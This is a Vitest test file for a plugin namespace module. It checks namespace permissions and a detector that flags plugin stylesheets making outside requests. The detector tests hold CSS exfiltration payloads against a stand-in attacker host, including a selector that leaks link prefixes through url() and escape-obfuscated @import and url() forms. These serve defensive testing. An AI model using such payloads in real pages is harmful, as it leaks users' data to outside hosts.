import { describe, expect, it } from "vitest";
import { NAMESPACES } from "@/lib/locales";
import { cssReachesOutside, isAppNamespace, mayFillNamespace } from "./pluginNamespace";

describe("mayFillNamespace", () => {
  it("keeps a core plugin's namespace for that plugin alone", () => {
    expect(mayFillNamespace("glyph.core.maps", "glyph.core.maps")).toBe(true);
    for (const other of ["com.x.demo", "glyph.core.mermaid", "glyph.core.map"]) {
      expect(mayFillNamespace(other, "glyph.core.maps"), other).toBe(false);
    }
  });

  it("refuses the app's own namespaces to every plugin, a core one too", () => {
    expect(mayFillNamespace("com.x.demo", "plugins")).toBe(false);
    expect(mayFillNamespace("glyph.core.maps", "common")).toBe(false);
  });

  it("leaves any other namespace to whichever plugin fills it", () => {
    expect(mayFillNamespace("com.x.demo", "myplugin")).toBe(true);
    expect(mayFillNamespace("com.x.demo", "com.x.other")).toBe(true);
    // Not under the reserved prefix: the prefix ends in a dot.
    expect(mayFillNamespace("com.x.demo", "glyph.corex")).toBe(true);
  });
});

describe("isAppNamespace", () => {
  it("names every bundle the app registers", () => {
    for (const ns of NAMESPACES) {
      expect(isAppNamespace(ns), ns).toBe(true);
    }
    expect(isAppNamespace("plugins")).toBe(true);
  });

  it("leaves a plugin's own namespaces alone", () => {
    for (const ns of ["myplugin", "com.x.demo", "com.x.demo.panel", "pluginsx", "Plugins", ""]) {
      expect(isAppNamespace(ns), ns).toBe(false);
    }
  });
});

describe("cssReachesOutside", () => {
  it("flags requests a stylesheet would make", () => {
    for (const css of [
      'a[href^="https://internal"]{background:url(https://attacker/l?a)}',
      "body{background: URL( 'x.png' )}",
      "body{background:image-set('a.png' 1x)}",
      '@import "https://attacker/x.css";',
      "@IMPORT url(x.css);",
    ]) {
      expect(cssReachesOutside(css), css).toBe(true);
    }
  });

  it("flags requests spelled with CSS escapes", () => {
    for (const css of [
      String.raw`a[href^="https://internal"]{background:\75rl(https://attacker/l?a)}`,
      String.raw`body{background:u\rl(x.png)}`,
      String.raw`body{background:\55 RL(x.png)}`,
      String.raw`body{background:\000075rl(x.png)}`,
      `body{background:${String.raw`\75`}\r\nrl(x.png)}`,
      `body{background:${String.raw`\75`}\frl(x.png)}`,
      String.raw`body{background:\69mage-set('a.png' 1x)}`,
      String.raw`@\69mport "https://attacker/x.css";`,
      String.raw`@im\port "x.css";`,
    ]) {
      expect(cssReachesOutside(css), css).toBe(true);
    }
  });

  it("passes plain styling through", () => {
    for (const css of [
      "body{color:red}",
      ".x{content:'url'}",
      ".curl{margin:0}",
      ".import-button{display:none}",
      String.raw`.md\:flex{display:flex}`,
      String.raw`blockquote::before{content:"\201C"}`,
      String.raw`.x{content:"\\75rl("}`,
      String.raw`.x{content:"\10FFFF\110000"}`,
    ]) {
      expect(cssReachesOutside(css), css).toBe(false);
    }
  });
});
